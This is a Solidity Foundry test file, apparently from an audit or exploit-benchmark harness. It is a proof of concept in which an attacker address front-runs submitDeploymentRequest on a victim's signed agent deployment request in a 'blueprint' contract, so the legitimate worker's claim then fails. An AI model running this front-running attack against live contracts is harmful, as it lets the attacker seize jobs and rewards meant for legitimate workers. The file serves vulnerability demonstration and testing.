// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";
import "forge-std/Test.sol";

contract Exploit_213_L15b1b2_r3 is ExhibitHarness {
    MockERC721 internal nft;
    uint256 internal constant PK = 0xA11CE;
    address internal signer;
    address internal relayer = address(0xBEEF);
    address internal worker1 = address(0xB0B1);
    address internal worker2 = address(0xB0B2);
    address internal attacker = address(0xA77AC);

    function _setupNft() internal {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        signer = vm.addr(PK);
        nft.mint(signer, 1);
        nft.mint(signer, 2);
    }

    function _createWithSig(bytes32 projectId, string memory proposal, uint256 tokenId)
        internal
        returns (bytes32 req)
    {
        string memory serverURL = "https://server";
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(relayer);
        req = blueprint.createAgentWithSigWithNFT(
            projectId, proposal, address(0), serverURL, sig, tokenId
        );
    }

    function _claimData(bytes32 projectId, bytes32 req) internal pure returns (bytes memory) {
        return abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectId, req);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _setupNft();

        bytes32 project1 = keccak256("project1");
        bytes32 req1 = _createWithSig(project1, "proposal1", 1);

        vm.prank(worker1);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), _claimData(project1, req1));
        assertTrue(okBefore, "legitimate claim before attack failed");

        bytes32 project2 = keccak256("project2");
        bytes32 req2 = _createWithSig(project2, "proposal2", 2);

        vm.prank(attacker);
        bool claimed = blueprint.submitDeploymentRequest(project2, req2);
        assertTrue(claimed, "attacker claim failed");

        vm.prank(worker2);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), _claimData(project2, req2));
        assertFalse(okAfter, "legitimate claim after attack succeeded");
    }
}
